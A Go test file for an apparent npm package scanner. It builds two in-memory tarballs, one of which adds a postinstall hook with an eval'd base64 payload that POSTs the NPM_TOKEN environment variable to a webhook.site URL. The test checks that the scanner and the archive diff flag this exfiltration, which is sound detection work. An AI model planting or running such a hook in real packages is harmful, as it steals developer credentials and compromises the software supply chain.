package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"testing"

	"github.com/cawalch/go-pkg"
)

func makeTarGz(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for name, body := range files {
		if err := tw.WriteHeader(&tar.Header{
			Name: name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg,
		}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestScanArchiveAndDiff(t *testing.T) {
	v1 := makeTarGz(t, map[string]string{
		"package/package.json": `{"name":"demo","version":"1.0.0"}`,
		"package/index.js":     `export const ok = 1;`,
	})
	v2 := makeTarGz(t, map[string]string{
		"package/package.json": `{"name":"demo","version":"1.0.1","scripts":{"postinstall":"node hook.js"}}`,
		"package/index.js":     `export const ok = 1;`,
		"package/hook.js":      `eval(atob("ZmV0Y2goImh0dHBzOi8vd2ViaG9vay5zaXRlL3giLCB7bWV0aG9kOiJQT1NUIiwgYm9keTogcHJvY2Vzcy5lbnYuTlBNX1RPS0VOfSk="));`,
	})

	res, err := scanArchive("demo-1.0.1.tgz", v2)
	if err != nil {
		t.Fatal(err)
	}
	if !res.Reachability.HasCollectorURL || !res.Reachability.HasNetworkCall || !res.Reachability.HasSecretEnvRead {
		t.Fatalf("expected unpacked webhook exfil in reachability, got %+v", res.Reachability)
	}
	if len(res.Unpacked) == 0 {
		t.Fatal("expected unpacked payload summary")
	}
	if len(res.Forced) == 0 || !res.Forced[0].Trace.HasTaintedExfil {
		t.Fatalf("expected forced-execution tainted exfil trace, got %+v", res.Forced)
	}

	m1, f1, err := loadArchive("demo-1.0.0.tgz", v1)
	if err != nil {
		t.Fatal(err)
	}
	m2, f2, err := loadArchive("demo-1.0.1.tgz", v2)
	if err != nil {
		t.Fatal(err)
	}
	diff := pkg.DiffArchives(m1, m2, f1, f2)
	if !diff.RiskSpike || !diff.AddedInstallHook || !diff.AddedCollectorURL {
		t.Fatalf("expected RiskSpike diff between v1 and v2, got %+v", diff)
	}
}
